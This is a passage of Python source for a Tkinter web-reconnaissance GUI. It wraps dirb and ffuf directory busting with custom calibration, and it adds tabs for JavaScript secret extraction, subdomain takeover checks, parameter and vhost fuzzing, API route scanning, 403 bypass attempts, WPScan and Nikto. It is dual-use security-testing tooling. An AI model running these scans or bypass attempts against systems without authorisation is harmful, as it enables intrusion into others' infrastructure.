                common += ["-fr", fspec["fr"]]
            # Global Burp proxy + custom headers (the tab owns rate + UA).
            if self._proxy_url():
                common += ["-x", self._proxy_url()]
            for h in self._all_headers():
                if not (cfg["ua"] and h.lower().startswith("user-agent:")):
                    common += ["-H", h]
            # Calibration probes go through ffuf, but the result filters dirb too.
            calib = {}
            if fspec["ac"]:
                if self.has_tool("ffuf"):
                    calib = self._ffuf_calibrate(base, common, w, exts)
                else:
                    self.append(w, "[!] Auto-calibrate needs ffuf installed; skipped.\n")
            if self.stop_requested:
                continue

            if "dirb" in tools and not self.stop_requested:
                self.update_status(f"dirb -> {base} ({i}/{len(targets)})")
                out = os.path.join(outdir, f"dirb_{tag}.txt")
                # -v prints every word (404s too) so the live feed sees each test
                cmd = ["dirb", base + "/", wls["dirb"], "-S", "-v", "-o", out]
                if not cfg["recursive"]:
                    cmd.append("-r")
                if rate:   # dirb is single-threaded, so a fixed delay == a rate cap
                    cmd += ["-z", str(max(1, 1000 // rate))]
                if cfg["ua"]:
                    cmd += ["-a", cfg["ua"]]
                # Global Burp proxy + headers, same as ffuf gets.
                if self._proxy_url():
                    if re.match(r'^https?://', self._proxy_url(), re.I):
                        cmd += ["-p", self._proxy_url()]
                    else:
                        self.append(w, "[*] dirb can't use a SOCKS proxy; "
                                       "its traffic won't be proxied.\n")
                for h in self._all_headers():
                    if not (cfg["ua"] and h.lower().startswith("user-agent:")):
                        cmd += ["-H", h]
                self._feed_begin("dirb", base, self._count_words(wls["dirb"]))
                # dirb block-buffers stdout into a pipe; force line buffering
                if shutil.which("stdbuf"):
                    cmd = ["stdbuf", "-oL"] + cmd
                self.run_stream(cmd, w, on_line=lambda ln, b=base, c=calib:
                                self._dirb_line(ln, b, w, add, fspec, c))
                self._feed["done"] = True

            if "ffuf" in tools and not self.stop_requested:
                self.update_status(f"ffuf -> {base} ({i}/{len(targets)})")
                cmd = ["ffuf", "-u", base + "/FUZZ", "-w", wls["ffuf"], "-ic"] + common
                if cfg["recursive"]:
                    cmd += ["-recursion", "-recursion-depth", "2"]
                hits = []
                self._feed_begin("ffuf", base, self._count_words(wls["ffuf"]))
                # stderr = banner + progress bar; stdout = one JSON line per response
                self.run_stream(cmd, w, merge_stderr=False, on_line=lambda ln, b=base:
                                self._ffuf_line(ln, b, w, add, fspec, calib, hits))
                self._feed["done"] = True
                if hits:
                    with open(os.path.join(outdir, f"ffuf_{tag}.txt"), "w") as fh:
                        fh.write("\n".join(hits) + "\n")

        rows = self._drop_prefix_wildcards(
            sorted(merged.values(), key=lambda e: e["url"].lower()), w)
        combined = os.path.join(outdir, "dirbust_combined.txt")
        with open(combined, "w") as f:
            f.write("url\tstatus\tsize\tfound_by\n")
            for e in rows:
                f.write(f"{e['url']}\t{e['status']}\t{e['size']}\t"
                        f"{','.join(sorted(e['sources']))}\n")
        self.state["dirs"] = [e["url"] for e in rows]
        both = sum(1 for e in rows if len(e["sources"]) > 1)

        def fill():
            # start_dirbust clears the table, but One-Stop calls run_dirbust
            # directly, so clear here too or rows pile up run after run.
            self.dirbust_tree.delete(*self.dirbust_tree.get_children())
            for e in rows:
                src = sorted(e["sources"])
                self.dirbust_tree.insert("", tk.END, values=(
                    e["url"], e["status"], e["size"],
                    "both" if len(src) > 1 else src[0]))
            self.dirbust_summary.config(
                text=f"Combined results: {len(rows)} unique paths "
                     f"({both} found by both) — double-click a row to copy its URL")
        self.master.after(0, fill)
        self.append(w, f"\n[+] {len(rows)} unique paths ({both} found by both) -> {combined}\n")
        self.update_status(f"Dir busting done. {len(rows)} paths -> {combined}")

    DIRBUST_WILDCARD_PROBES = 300   # max extra requests for the prefix check

    def _drop_prefix_wildcards(self, rows, w):
        """Drop hits that only exist because a shorter hit is a prefix rule.
        Many apps answer every path starting with /api or /rest with the same
        error (Express "Unexpected path: /apis"), so /apis, /restaurants and
        /restricted look found. A hit is a prefix wildcard when path+random
        returns the same status and page; a wildcard hit that extends another
        wildcard hit on the same host is dropped and the shorter one kept."""
        if not rows or self.stop_requested:
            return rows
        rnd = self._rand_token(6)
        wild = {}
        for e in rows[:self.DIRBUST_WILDCARD_PROBES]:
            if self.stop_requested:
                return rows
            u = urlsplit(e["url"])
            path = u.path or "/"
            if path == "/":
                continue
            c1, _s, b1 = self._curl_probe(e["url"], want_body=True)
            c2, _s, b2 = self._curl_probe(e["url"] + rnd, want_body=True)
            if c1 and c1 == c2 and self._similar(self._strip_echo(b1, path),
                                                 self._strip_echo(b2, path + rnd)):
                wild[e["url"]] = (u.scheme + "://" + u.netloc.lower(), path.lower(), c1)
        drop = set()
        for url, (origin, path, code) in wild.items():
            for other, (o2, p2, c2) in wild.items():
                if other != url and o2 == origin and c2 == code and path.startswith(p2):
                    drop.add(url)
                    break
        if drop:
            kept = sorted({wild[u][1] for u in wild if u not in drop})
            self.append(w, f"\n[*] {len(drop)} hit(s) dropped: same page as the shorter "
                           f"prefix {', '.join(p + '*' for p in kept)} (every path "
                           f"starting with it answers alike, so they aren't real paths)\n")
        return [e for e in rows if e["url"] not in drop]

    DIRB_HIT_RE = re.compile(r'^\+ (\S+) \(CODE:(\d+)\|SIZE:(\d+)\)')
    DIRB_DIR_RE = re.compile(r'^==> DIRECTORY: (\S+)')

    @staticmethod
    def _rel(url, base):
        return (url[len(base):] or "/") if url.startswith(base) else url

    def _dirb_line(self, line, base, w, add, fspec, calib):
        ln = line.strip()
        m = self.DIRB_HIT_RE.match(ln)
        if m:   # with -v dirb reports every word; 404 = not found
            url, code, size = m.groups()
            # dirb only gives status + size. When calibration (or -fw/-fl)
            # needs word/line counts, fetch the candidate and count them the
            # way ffuf does, or a catch-all page with jittering size (CSRF
            # token, nonce) would pass as a hit.
            rec = {"status": int(code), "length": int(size)}
            rule = calib.get(int(code))
            if code != "404" and ((rule and rule[0] != "length")
                                  or fspec["fw"] or fspec["fl"]) \
                    and self._ffuf_is_hit(rec, {**fspec, "fw": [], "fl": []}, {}):
                _c, _s, body = self._curl_probe(url, want_body=True)
                rec.update(words=len(body.split(" ")), lines=len(body.split("\n")))
            hit = code != "404" and self._ffuf_is_hit(rec, fspec, calib)
            self._feed_push(self._rel(url, base), code, size, hit)
            if hit:
                add(url, code, size, "dirb")
                self.append(w, f"[dirb] {url}  [{code}]  {size} B\n")
            return
        m = self.DIRB_DIR_RE.match(ln)
        if m:
            add(m.group(1), "DIR", "", "dirb")
            self.append(w, f"[dirb] {m.group(1)}  [DIRECTORY]\n")
        elif ln.startswith("(!)"):   # dirb warnings/errors
            self.append(w, f"[dirb] {ln}\n")

    def _ffuf_line(self, line, base, w, add, fspec, calib, hits):
        try:
            r = json.loads(line)
        except ValueError:
            if line.strip():
                self.append(w, f"[ffuf] {line.strip()}\n")
            return
        url, code, size = r.get("url", ""), r.get("status", 0), r.get("length", 0)
        # A blank wordlist line (dirb's common.txt starts with one) requests
        # the base URL itself; that's not a discovered path.
        hit = self._rel(url, base) not in ("/", "") and self._ffuf_is_hit(r, fspec, calib)
        self._feed_push(self._rel(url, base), code, size, hit)
        if hit:
            add(url, code, size, "ffuf")
            hits.append(f"{url}\t{code}\t{size}")
            self.append(w, f"[ffuf] {url}  [{code}]  {size} B  "
                           f"(words {r.get('words')}, lines {r.get('lines')})\n")

    @staticmethod
    def _expand_wordlist(src, exts, bare, dst):
        """Write `src` to `dst` with each extension appended to every word
        (word -> word.aspx, word.html; plus the bare word if `bare`). Comment
        and blank lines are dropped, entries de-duplicated. Words ending in '/'
        are directories, so they're kept bare and never get an extension.
        Returns the number of entries written."""
        seen, n = set(), 0
        with open(src, encoding="utf-8", errors="surrogateescape") as fin, \
                open(dst, "w", encoding="utf-8", errors="surrogateescape") as fout:
            for line in fin:
                word = line.strip()
                if not word or word.startswith("#"):
                    continue
                if word.endswith("/"):
                    cands = [word] if bare else []
                else:
                    cands = ([word] if bare else []) + [word + e for e in exts]
                for c in cands:
                    if c not in seen:
                        seen.add(c)
                        fout.write(c + "\n")
                        n += 1
        return n

    @staticmethod
    def _ffuf_is_hit(r, fspec, calib):
        code, size = r.get("status", 0), r.get("length", 0)
        words, lines = r.get("words"), r.get("lines")
        if fspec["mc"] != "all" and not in_ranges(code, fspec["mc"]):
            return False
        if (in_ranges(code, fspec["fc"]) or in_ranges(size, fspec["fs"])
                or (words is not None and in_ranges(words, fspec["fw"]))
                or (lines is not None and in_ranges(lines, fspec["fl"]))):
            return False
        rule = calib.get(code)   # auto-calibration: (field, value(s)) per status
        if rule:
            vals = rule[1]
            v = r.get(rule[0])
            if (v in vals) if isinstance(vals, (set, frozenset)) else v == vals:
                return False
        return True

    def _ffuf_calibrate(self, base, common, w, exts=()):
        """Our own -ac: request a few paths that can't exist and learn what the
        server's "not found" looks like per status code (size, else words,
        else lines). ffuf's built-in -ac can't be used because it would also
        hide those responses from the live feed.

        With extensions, each one is probed too: IIS/ASP.NET typically serves
        a different not-found page for /x.aspx than for /x, so each extension
        gets its own signature (a code's rule may then hold several values)."""
        rnd = lambda n: "".join(random.choices(string.ascii_lowercase + string.digits, k=n))
        probes = [rnd(8), rnd(16), rnd(32), "admin" + rnd(8), ".htaccess" + rnd(8), rnd(10) + "/"]
        for e in exts:
            probes += [rnd(10) + e, rnd(18) + e]
        tmp = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
        tmp.write("\n".join(probes) + "\n")
        tmp.close()
        self.append(w, f"[*] Auto-calibrating against {base} ({len(probes)} probe requests) ...\n")
        recs = []

        def grab(ln):
            try:
                recs.append(json.loads(ln))
            except ValueError:
                pass
        try:
            self.run_stream(["ffuf", "-u", base + "/FUZZ", "-w", tmp.name] + common,
                            w, on_line=grab, echo=False, merge_stderr=False)
        finally:
            os.unlink(tmp.name)
        def kind(r):   # which probe class a response belongs to ("" = bare word)
            path = urlsplit(r.get("url", "")).path
            return next((e for e in sorted(exts, key=len, reverse=True)
                         if path.endswith(e)), "")

        by_code = {}
        for r in recs:
            by_code.setdefault(r.get("status"), {}).setdefault(kind(r), []).append(r)
        calib = {}
        for code, classes in by_code.items():
            for field in ("length", "words", "lines"):
                per_class = [{r.get(field) for r in rs} for rs in classes.values()]
                if all(len(v) == 1 for v in per_class):   # stable within each class
                    vals = set().union(*per_class)
                    calib[code] = (field, vals.pop() if len(vals) == 1 else frozenset(vals))
                    break
        if calib:
            def fmt(v):
                return "/".join(map(str, sorted(v))) if isinstance(v, frozenset) else v
            desc = ", ".join(f"{c} with {f}={fmt(v)}" for c, (f, v) in sorted(calib.items()))
            self.append(w, f"[*] Calibration: treating {desc} as not-found\n")
        else:
            self.append(w, "[!] Calibration found no stable not-found signature.\n")
        return calib

    # ================================================================== #
    # Recon and discovery pages (JS & Secrets · Takeover · Params · Vhosts)
    # ================================================================== #
    def _mini_targets(self, parent, label, load_buttons):
        """A small multiline target box + a row of 'load from stage' buttons.
        load_buttons: list of (text, callable). Returns the Text widget."""
        ttk.Label(parent, text=label).grid(row=0, column=0, columnspan=4,
                                           sticky="w", padx=4, pady=(4, 0))
        box = tk.Text(parent, height=4, wrap=tk.NONE, font=("Courier New", 10))
        box.grid(row=1, column=0, columnspan=4, sticky="ew", padx=4, pady=4)
        box._gr_input = True            # Clear Input target
        parent.columnconfigure(0, weight=1)
        bar = ttk.Frame(parent)
        bar.grid(row=2, column=0, columnspan=4, sticky="w", padx=4)
        for text, cmd in load_buttons:
            ttk.Button(bar, text=text, command=cmd).pack(side="left", padx=(0, 4))
        return box

    def _fill(self, widget, items, kind="text"):
        if not items:
            messagebox.showinfo("No data", "Nothing available from that stage yet.")
            return
        if kind == "text":
            widget.delete("1.0", tk.END)
            widget.insert("1.0", "\n".join(items))
        else:
            widget.delete(0, tk.END)
            widget.insert(0, items[0])

    # --- JS & Secrets ----------------------------------------------------- #
    def _build_js_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="JS & Secrets")
        self.js_input = self._mini_targets(
            tab, "JavaScript URLs, or page URLs/hosts to crawl for .js:",
            [("Load found URLs", lambda: self._fill(self.js_input, self.state["urls"])),
             ("Load live hosts", lambda: self._fill(self.js_input, self.state["live_hosts"]))])
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        self.js_crawl = tk.BooleanVar(value=True)
        self.js_endpoints = tk.BooleanVar(value=True)
        self.js_secrets = tk.BooleanVar(value=True)
        self.js_beautify = tk.BooleanVar(value=True)
        ttk.Checkbutton(opt, text="Crawl hosts with katana to find .js (if inputs aren't .js)",
                        variable=self.js_crawl).pack(side="left")
        ttk.Checkbutton(opt, text="Endpoints", variable=self.js_endpoints).pack(side="left", padx=6)
        ttk.Checkbutton(opt, text="Secrets", variable=self.js_secrets).pack(side="left")
        ttk.Checkbutton(opt, text="Beautify (unminify)",
                        variable=self.js_beautify).pack(side="left", padx=6)
        btn = ttk.Button(tab, text="Analyze JavaScript", command=self.start_js)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["js"] = self._make_output(tab)

    # --- Subdomain takeover ----------------------------------------------- #
    def _build_takeover_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Takeover")
        self.takeover_input = self._mini_targets(
            tab, "Subdomains / hosts to check for dangling CNAME takeover:",
            [("Load found subdomains",
              lambda: self._fill(self.takeover_input, self.state["subdomains"])),
             ("Load live hosts",
              lambda: self._fill(self.takeover_input, self.state["live_hosts"])),
             ("Load checked scope",
              lambda: self._fill(self.takeover_input,
                                 [h[2:] if h.startswith("*.") else h
                                  for h in self.scope_checked_hosts()]))])
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        self.tko_dnsx = tk.BooleanVar(value=True)
        self.tko_nuclei = tk.BooleanVar(value=True)
        self.tko_subzy = tk.BooleanVar(value=True)
        ttk.Checkbutton(opt, text="dnsx CNAME map", variable=self.tko_dnsx).pack(side="left")
        ttk.Checkbutton(opt, text="nuclei takeover templates",
                        variable=self.tko_nuclei).pack(side="left", padx=6)
        ttk.Checkbutton(opt, text="subzy (if installed)",
                        variable=self.tko_subzy).pack(side="left")
        btn = ttk.Button(tab, text="Check takeovers", command=self.start_takeover)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["takeover"] = self._make_output(tab)

    # --- Parameter discovery (arjun) -------------------------------------- #
    def _build_params_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Parameters")
        self.params_input = self._mini_targets(
            tab, "URLs/endpoints to probe for hidden parameters (arjun):",
            [("Load found URLs",
              lambda: self._fill(self.params_input, self.state["urls"])),
             ("Load live URLs",
              lambda: self._fill(self.params_input, self.state.get("live_urls", [])))])
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        ttk.Label(opt, text="Method:").pack(side="left")
        self.params_method = ttk.Combobox(opt, state="readonly", width=6,
                                          values=["GET", "POST", "JSON", "XML"])
        self.params_method.set("GET")
        self.params_method.pack(side="left", padx=4)
        ttk.Label(opt, text="Threads:").pack(side="left")
        self.params_threads = tk.IntVar(value=5)
        ttk.Spinbox(opt, from_=1, to=50, width=5,
                    textvariable=self.params_threads).pack(side="left", padx=4)
        btn = ttk.Button(tab, text="Find parameters", command=self.start_params)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["params"] = self._make_output(tab)

    # --- Virtual-host fuzzing --------------------------------------------- #
    def _build_vhost_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Vhosts")
        tab.columnconfigure(1, weight=1)
        ttk.Label(tab, text="Target (host or IP to send requests to):"
                  ).grid(row=0, column=0, sticky="w", padx=4, pady=3)
        self.vhost_target = ttk.Entry(tab)
        self.vhost_target._gr_input = True
        self.vhost_target.grid(row=0, column=1, sticky="ew", padx=4)
        ttk.Label(tab, text="Base domain (FUZZ.<base> in Host header):"
                  ).grid(row=1, column=0, sticky="w", padx=4, pady=3)
        self.vhost_domain = ttk.Entry(tab)
        self.vhost_domain._gr_input = True
        self.vhost_domain.grid(row=1, column=1, sticky="ew", padx=4)
        ttk.Label(tab, text="Wordlist:").grid(row=2, column=0, sticky="w", padx=4, pady=3)
        wlf = ttk.Frame(tab)
        wlf.grid(row=2, column=1, sticky="ew", padx=4)
        wlf.columnconfigure(0, weight=1)
        self.vhost_wordlist = tk.StringVar(value=self.best_vhost_wordlist() or "")
        ttk.Entry(wlf, textvariable=self.vhost_wordlist).grid(row=0, column=0, sticky="ew")
        ttk.Button(wlf, text="Browse…",
                   command=lambda: self._browse_wordlist(self.vhost_wordlist)
                   ).grid(row=0, column=1, padx=4)
        self.vhost_https = tk.BooleanVar(value=False)
        ttk.Checkbutton(tab, text="Use HTTPS", variable=self.vhost_https
                        ).grid(row=3, column=1, sticky="w", padx=4)
        btn = ttk.Button(tab, text="Fuzz virtual hosts", command=self.start_vhost)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["vhost"] = self._make_output(tab)

    @staticmethod
    def best_vhost_wordlist():
        for p in ("/usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt",
                  "/usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt",
                  "/usr/share/wordlists/amass/subdomains-top1mil-5000.txt",
                  "/usr/share/seclists/Discovery/DNS/namelist.txt"):
            if os.path.isfile(p):
                return p
        return None

    # --- API route discovery (kiterunner) --------------------------------- #
    def _build_api_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="API Routes")
        self.api_input = self._mini_targets(
            tab, "API hosts / base URLs to scan for routes (kiterunner):",
            [("Load live hosts",
              lambda: self._fill(self.api_input, self.state.get("live_urls")
                                 or self.state["live_hosts"])),
             ("Load checked scope",
              lambda: self._fill(self.api_input,
                                 [h[2:] if h.startswith("*.") else h
                                  for h in self.scope_checked_hosts()]))])
        wl = ttk.LabelFrame(tab, text="Wordlist", padding=6)
        wl.grid(row=3, column=0, columnspan=4, sticky="ew", padx=4, pady=(4, 2))
        wl.columnconfigure(1, weight=1)
        ttk.Label(wl, text="File (.kite or .txt):").grid(row=0, column=0, sticky="w")
        self.api_wordlist = tk.StringVar(value=self.best_api_wordlist() or "")
        ttk.Entry(wl, textvariable=self.api_wordlist).grid(row=0, column=1, sticky="ew", padx=4)
        ttk.Button(wl, text="Browse…",
                   command=lambda: self._browse_wordlist(self.api_wordlist)
                   ).grid(row=0, column=2)
        dlbtn = ttk.Button(wl, text="Download kite wordlists…",
                           command=self.start_kite_download)
        dlbtn.grid(row=1, column=0, columnspan=2, sticky="w", pady=(4, 0))
        self.run_buttons.append(dlbtn)
        ttk.Label(wl, text="routes-small (~0.4 MB) + optional routes-large (~36 MB) "
                          "from Assetnote", foreground="#888"
                  ).grid(row=2, column=0, columnspan=3, sticky="w")

        self.api_adv = Advanced(tab)
        self.api_adv.grid(row=4, column=0, columnspan=4, sticky="ew", padx=4)
        an = ttk.Frame(self.api_adv.body)
        an.grid(row=0, column=0, sticky="w", pady=2)
        ttk.Label(an, text="Assetnote list (-A):").pack(side="left")
        self.api_assetnote = ttk.Entry(an)
        self.api_assetnote.pack(side="left", padx=4)
        ttk.Label(an, text="e.g. apiroutes-210328 (auto-downloads; overrides the file)",
                  foreground="#888").pack(side="left")
        opt = ttk.Frame(self.api_adv.body)
        opt.grid(row=1, column=0, sticky="w", pady=2)
        self.api_depth = tk.IntVar(value=1)
        self.api_conns = tk.IntVar(value=3)
        for label, var, high in (("Preflight depth:", self.api_depth, 5),
                                 ("Conns/host:", self.api_conns, 20)):
            ttk.Label(opt, text=label).pack(side="left")
            ttk.Spinbox(opt, from_=1, to=high, width=4, textvariable=var
                        ).pack(side="left", padx=(4, 12))
        for item in (self.api_assetnote, self.api_depth, self.api_conns):
            self.api_adv.track(item)
        btn = ttk.Button(tab, text="Scan API routes", command=self.start_kiterunner)
        btn.grid(row=5, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["api"] = self._make_output(tab)

    KITE_DIR = os.path.expanduser("~/.cache/kiterunner")
    KITE_CDN = "https://wordlists-cdn.assetnote.io/data/kiterunner/"

    @staticmethod
    def best_api_wordlist():
        import glob as _glob
        # routes-small is the sensible default (fast, broad); then any other .kite
        small = os.path.join(GhostReconGUI.KITE_DIR, "routes-small.kite")
        if os.path.isfile(small):
            return small
        kites = _glob.glob(os.path.join(GhostReconGUI.KITE_DIR, "*.kite")) \
            + _glob.glob(os.path.expanduser("~/*.kite")) \
            + _glob.glob("/usr/share/wordlists/**/*.kite", recursive=True)
        if kites:
            return kites[0]
        for p in ("/usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt",
                  "/usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt"):
            if os.path.isfile(p):
                return p
        return None

    # ================================================================== #
    # Web scan pages (403 Bypass · WPScan · Nikto)
    # ================================================================== #
    # --- 403 bypass ------------------------------------------------------- #
    def _build_bypass_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="403 Bypass")
        self.bypass_input = self._mini_targets(
            tab, "Forbidden/▲401 URLs to try to bypass (one per line):",
            [("Load 403/401 from Dir Busting", self._load_forbidden_dirs)])
        btn = ttk.Button(tab, text="Try bypass techniques", command=self.start_bypass)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.bypass_thorough = tk.BooleanVar(value=False)
        ttk.Checkbutton(
            tab, text="Thorough (full header matrix — many more requests/URL)",
            variable=self.bypass_thorough).grid(row=3, column=0, sticky="w", padx=4, pady=(4, 0))
        self.outputs["bypass"] = self._make_output(tab)

    def _load_forbidden_dirs(self):
        urls = []
        for iid in getattr(self, "dirbust_tree", None).get_children() \
                if getattr(self, "dirbust_tree", None) else []:
            vals = self.dirbust_tree.item(iid)["values"]
            if len(vals) >= 2 and str(vals[1]) in ("401", "403"):
                urls.append(str(vals[0]))
        self._fill(self.bypass_input, urls)

    # --- WPScan ----------------------------------------------------------- #
    def _build_wpscan_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="WPScan")
        tab.columnconfigure(1, weight=1)
        ttk.Label(tab, text="WordPress URL:").grid(row=0, column=0, sticky="w", padx=4, pady=3)
        self.wpscan_url = ttk.Entry(tab)
        self.wpscan_url._gr_input = True
        self.wpscan_url.grid(row=0, column=1, sticky="ew", padx=4)
        opt = ttk.Frame(tab)
        opt.grid(row=1, column=0, columnspan=2, sticky="w", padx=4, pady=2)
        self.wp_enum = {}
        for code, label in (("vp", "vuln plugins"), ("vt", "vuln themes"),
                            ("u", "users"), ("cb", "config backups")):
            var = tk.BooleanVar(value=code in ("vp", "u"))
            self.wp_enum[code] = var
            ttk.Checkbutton(opt, text=label, variable=var).pack(side="left", padx=3)
        self.wp_stealth = tk.BooleanVar(value=True)
        ttk.Checkbutton(opt, text="stealthy", variable=self.wp_stealth).pack(side="left", padx=6)
        tok = ttk.Frame(tab)
        tok.grid(row=2, column=0, columnspan=2, sticky="ew", padx=4, pady=2)
        ttk.Label(tok, text="API token (optional, for CVE data):").pack(side="left")
        self.wp_token = ttk.Entry(tok, show="*")
        self.wp_token.pack(side="left", fill="x", expand=True, padx=4)
        btn = ttk.Button(tab, text="Scan WordPress", command=self.start_wpscan)
        btn.grid(row=3, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["wpscan"] = self._make_output(tab)

    # --- Nikto ------------------------------------------------------------ #
    def _build_nikto_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Nikto")
        self.nikto_input = self._mini_targets(
            tab, "URLs / hosts for a Nikto web-server scan:",
            [("Load live hosts",
              lambda: self._fill(self.nikto_input, self.state.get("live_urls")
                                 or self.state["live_hosts"]))])
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        ttk.Label(opt, text="Tuning:").pack(side="left")
        self.nikto_tuning = ttk.Entry(opt, width=12)
        self.nikto_tuning.pack(side="left", padx=4)
        ttk.Label(opt, text="(e.g. 1234b; blank = default)").pack(side="left")
        self.nikto_ssl = tk.BooleanVar(value=False)
        ttk.Checkbutton(opt, text="Force SSL", variable=self.nikto_ssl).pack(side="left", padx=6)
        btn = ttk.Button(tab, text="Run Nikto", command=self.start_nikto)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["nikto"] = self._make_output(tab)

    # ------------------------------------------------------------------ #
    # Recon+/Web Scan runners
    # ------------------------------------------------------------------ #
    def _lines_from(self, widget):
        return [ln.strip() for ln in widget.get("1.0", tk.END).splitlines() if ln.strip()]

    def _curl_probe(self, url, extra_headers=None, method="GET", resolve=None,
                    want_body=False, raw=False):
        """curl returning (status, size) for url, honouring global proxy/headers.
        Returns (None, None) on error. want_body=True returns
        (status, size, body) with the body decoded (first 64 KB), or as bytes
        with raw=True."""
        # --path-as-is: without it curl collapses /./ and /../ before sending,
        # so bypass mutations like /admin/. or //admin/.. never hit the wire.
        # -g: don't treat [] {} in a URL as curl globs.
        marker = "\n__GR_CURL__"
        cmd = ["curl", "-s", "-k", "-g", "--path-as-is",
               "-o", "-" if want_body else "/dev/null",
               "-w", (marker if want_body else "") + "%{http_code} %{size_download}",
               "--max-time", "12"]
        # -X HEAD makes curl wait for a body that never comes (hangs until
        # --max-time on keep-alive servers); -I is the real HEAD request.
        cmd += ["-I"] if method == "HEAD" else ["-X", method]
        if self._proxy_url():
            cmd += ["-x", self._proxy_url()]
        for h in self._all_headers():
            cmd += ["-H", h]
        for h in (extra_headers or []):
            cmd += ["-H", h]
        if resolve:
            cmd += ["--resolve", resolve]
        cmd.append(url)
        try:
            r = subprocess.run(cmd, capture_output=True, timeout=15)
        except (subprocess.SubprocessError, OSError):
            return (None, None, b"" if raw else "") if want_body else (None, None)
        out, body = r.stdout, b""
        if want_body:
            body, _, out = out.rpartition(marker.encode())
        code, _, size = out.decode(errors="replace").strip().partition(" ")
        code = code if code.isdigit() and code != "000" else None
        if want_body:
            body = body[:65536]
            return code, size or "0", (body if raw else body.decode(errors="replace"))
        return code, size or "0"

    @staticmethod
    def _strip_echo(body, path):
        """Remove the request path as a page may echo it (raw, URL-decoded
        once/twice, HTML-escaped), so catch-all pages compare equal."""
        import html as _html
        from urllib.parse import unquote
        forms = {path, unquote(path), unquote(unquote(path))}
        forms |= {_html.escape(f) for f in list(forms)}
        # case-insensitive: clients/servers normalise %2e -> %2E on the way
        for f in sorted((f for f in forms if len(f) > 1), key=len, reverse=True):
            body = re.sub(re.escape(f), "", body, flags=re.I)
        return body

    @staticmethod
    def _similar(a, b, max_abs=32, rel=0.1):
        """True if two response bodies are the same page apart from a small
        dynamic part (nonce, CSRF token, timestamp): at most max(max_abs,
        rel * length) characters differ. A ratio alone is too strict on
        small pages, where a 24-char nonce is already 10% of the body."""
        import difflib
        if a == b:
            return True
        if not a or not b:
            return False
        longest = max(len(a), len(b))
        # tiny pages: never let the fixed allowance swallow most of the body
        allowed = max(rel * longest, min(max_abs, 0.25 * longest))
        if abs(len(a) - len(b)) > allowed:
            return False
        sm = difflib.SequenceMatcher(None, a, b, autojunk=False)
        matched = sum(blk.size for blk in sm.get_matching_blocks())
        return longest - matched <= allowed

    # ---- JS analysis ---- #
    def start_js(self):
        items = self._lines_from(self.js_input)
        if not items:
            messagebox.showwarning("Input", "Enter JS URLs or hosts.")
            return
        self._launch(self.run_js, self.outputs["js"], (items,))

    def run_js(self, items):
        w = self.outputs["js"]
        if not self.require(w, "curl"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', items[0]).split("/")[0])
        js_urls = [u for u in items if re.search(r'\.js(\?|$)', u, re.I)]
        hosts = self.scope_filter([u for u in items if u not in js_urls], w)
        if hosts and self.js_crawl.get() and self.has_tool("katana"):
            self.append(w, f"[*] Crawling {len(hosts)} host(s) with katana for .js URLs ...\n")
            for h in hosts:
                if self.stop_requested:
                    break
                url = h if h.startswith("http") else f"https://{h}"
                lines = self.run_stream(self.augment(
                    ["katana", "-u", url, "-silent", "-jc", "-d", "2", "-ct", "10m"],
                    "katana"), w, idle_timeout=180)
                js_urls += [ln.strip() for ln in lines if re.search(r'\.js(\?|$)', ln, re.I)]
        elif hosts and not self.has_tool("katana"):
            self.append(w, "[!] katana not installed; treating all inputs as JS URLs.\n")
            js_urls += hosts
        # direct .js inputs and crawled ones (often third-party CDNs) obey
        # scope enforcement like everything else
        js_urls = self.scope_filter(sorted(set(js_urls)), w)
        if not js_urls:
            self.append(w, "[!] No .js URLs found to analyze.\n")
            return
        self.append(w, f"[*] Analyzing {len(js_urls)} JS file(s) ...\n")
        has_jsluice = self.has_tool("jsluice")
        all_ep, all_sec = set(), []
        beautify_on = self.js_beautify.get()
        bdir = os.path.join(outdir, "js_beautified")
        warned_no_beautify = [False]
        for i, ju in enumerate(js_urls, 1):
            if self.stop_requested:
                self.append(w, "\n[!] Stopped.\n")
                break
            self.update_status(f"JS {i}/{len(js_urls)}: {ju[:60]}")
            tmp = tempfile.NamedTemporaryFile("w+", suffix=".js", delete=False)
            tmp.close()
            cmd = ["curl", "-s", "-k", "--max-time", "20", "-o", tmp.name]
            if self._proxy_url():
                cmd += ["-x", self._proxy_url()]
            for h in self._all_headers():
                cmd += ["-H", h]
            cmd.append(ju)
            try:
                subprocess.run(cmd, capture_output=True, timeout=25)
                body = open(tmp.name, errors="replace").read()
            except (subprocess.SubprocessError, OSError) as e:
